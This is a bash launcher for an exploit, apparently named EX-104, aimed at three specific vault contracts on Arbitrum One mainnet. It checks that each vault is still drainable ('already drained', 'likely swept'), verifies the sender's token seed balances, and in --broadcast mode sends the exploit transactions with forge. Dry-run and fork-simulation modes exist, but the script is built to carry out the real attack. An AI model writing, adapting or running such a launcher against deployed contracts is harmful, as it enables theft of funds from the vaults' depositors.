#!/usr/bin/env bash
# EX-104 guarded execution wrapper — default is DRY-RUN; no tx is signed/sent unless
# --broadcast AND CONFIRM_BROADCAST=YES_BROADCAST_EX104 are both supplied.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"; FORK_SIM=0
usage() {
  cat <<'USAGE'
Usage: ./run.sh [--dry-run | --broadcast] [--fork-sim]
Env: RPC_URL (required, chain id 42161), PRIVATE_KEY (required for broadcast, optional for dry-run),
     EX104_VAULT=all|0|2|4 (default all), CONFIRM_BROADCAST=YES_BROADCAST_EX104 (mandatory with --broadcast),
     FORK_URL (optional for --fork-sim; default public Arbitrum RPC).
Default dry-run performs read-only preflight and forge-script simulation without --broadcast.
USAGE
}
while [ $# -gt 0 ]; do
  case "$1" in
    --dry-run) MODE="dry-run" ;;
    --broadcast) MODE="broadcast" ;;
    --fork-sim) FORK_SIM=1 ;;
    --help|-h) usage; exit 0 ;;
    *) echo "ABORT: unknown argument $1" >&2; usage >&2; exit 2 ;;
  esac
  shift
done

if [ "$FORK_SIM" = "1" ]; then
  echo "Running local fork simulation (no signing/broadcast; uses vm.prank and test whales)"
  forge test --match-contract Ex104ForkTest -vv
  exit $?
fi

: "${RPC_URL:?ABORT: export RPC_URL (Arbitrum One RPC; no keys are stored in this package)}"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL" 2>/dev/null || true)"
[ "$CHAIN_ID" = "42161" ] || { echo "ABORT: chain-id is '$CHAIN_ID', expected 42161 (Arbitrum One)" >&2; exit 1; }
VAULT_GROUP="${EX104_VAULT:-all}"
case "$VAULT_GROUP" in all|0|2|4) ;; *) echo "ABORT: EX104_VAULT must be all, 0, 2 or 4" >&2; exit 2;; esac

ROUTER=0xb02f47f326586a78c0a4b77762a068adF1aE12aD
VAULTS=(0xC0CD6C42Ab4535E012Ffa9BC98469073b20eC450 0x4491DBE73BCdabda37e7af060C5cA88A440aAc51 0xDE28B7760bded7A8F3807e71A735Ed0eea6BAC59)
echo "Preflight: Arbitrum chain id 42161; legacy router $ROUTER"
for v in "${VAULTS[@]}"; do
  ROUTER_V="$(cast call --rpc-url "$RPC_URL" "$v" 'router()(address)' | awk '{print $1}')"
  TL0="$(cast call --rpc-url "$RPC_URL" "$v" 'totalLiquidity0()(uint256)' | awk '{print $1}')"
  NFT="$(cast call --rpc-url "$RPC_URL" "$v" 'totalLiquidityNFT()(uint256)' | awk '{print $1}')"
  echo "  vault $v router=$ROUTER_V totalLiquidity0=$TL0 totalLiquidityNFT=$NFT"
  [ "${ROUTER_V,,}" = "${ROUTER,,}" ] || { echo "ABORT: vault $v router changed" >&2; exit 1; }
  [ "$TL0" = "0" ] || { echo "ABORT: vault $v totalLiquidity0 is no longer zero (likely swept)" >&2; exit 1; }
  [ "$NFT" != "0" ] || { echo "ABORT: vault $v already drained (totalLiquidityNFT=0)" >&2; exit 1; }
done

if [ "$MODE" = "dry-run" ]; then
  if [ -n "${PRIVATE_KEY:-}" ]; then
    echo "DRY-RUN: forge script simulation without --broadcast; no transaction will be sent"
    EX104_PREFLIGHT_ONLY=0 forge script script/Ex104Exploit.s.sol:Ex104Exploit --rpc-url "$RPC_URL" -vvvv
  else
    echo "DRY-RUN: PRIVATE_KEY not set -> read-only preflight-only forge script (no signing)"
    EX104_PREFLIGHT_ONLY=1 forge script script/Ex104Exploit.s.sol:Ex104Exploit --rpc-url "$RPC_URL" -vvvv
  fi
  exit 0
fi

# ---- broadcast mode: explicit env gate, key from env only, balance checks ----
if [ "${CONFIRM_BROADCAST:-}" != "YES_BROADCAST_EX104" ]; then
  echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX104" >&2; exit 1
fi
: "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally for broadcast (never put it in a file)}"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
BAL="$(cast balance --rpc-url "$RPC_URL" "$SENDER" 2>/dev/null | awk '{print $1}')"
if [ "$BAL" = "0" ]; then echo "ABORT: sender $SENDER has zero ETH for gas" >&2; exit 1; fi
# seed balances: WETH >= 0.002 WETH (covers vault2+vault4 desired separately if done sequentially), ARB >= 1.01 ARB, WBTC >= 148 sats, USDC >= 2059 units
WETH=0x82aF49447D8a07e3bd95BD0d56f35241523fBab1; ARB=0x912CE59144191C1204E64559FE8253a0e49E6548; WBTC=0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f; USDC=0xaf88d065e77c8cC2239327C5EDb3A432268e5831
for pair in "$WETH 1001000000000000" "$ARB 1010000000000000000" "$WBTC 148" "$USDC 2059"; do
  set -- $pair
  b="$(cast call --rpc-url "$RPC_URL" "$1" 'balanceOf(address)(uint256)' "$SENDER" | awk '{print $1}')"
  if python3 - "$b" "$2" <<'PY'
import sys
b=int(sys.argv[1]); need=int(sys.argv[2])
if b < need: raise SystemExit(1)
PY
  then :; else echo "ABORT: sender seed balance below required for token $1 (need $2)" >&2; exit 1; fi
done
echo "BROADCAST ENABLED: chain=42161 vault=$VAULT_GROUP sender=$SENDER; submitting via RPC_URL (Arbitrum sequencer; no public mempool)"
EX104_PREFLIGHT_ONLY=0 forge script script/Ex104Exploit.s.sol:Ex104Exploit --rpc-url "$RPC_URL" --broadcast --slow -vvvv
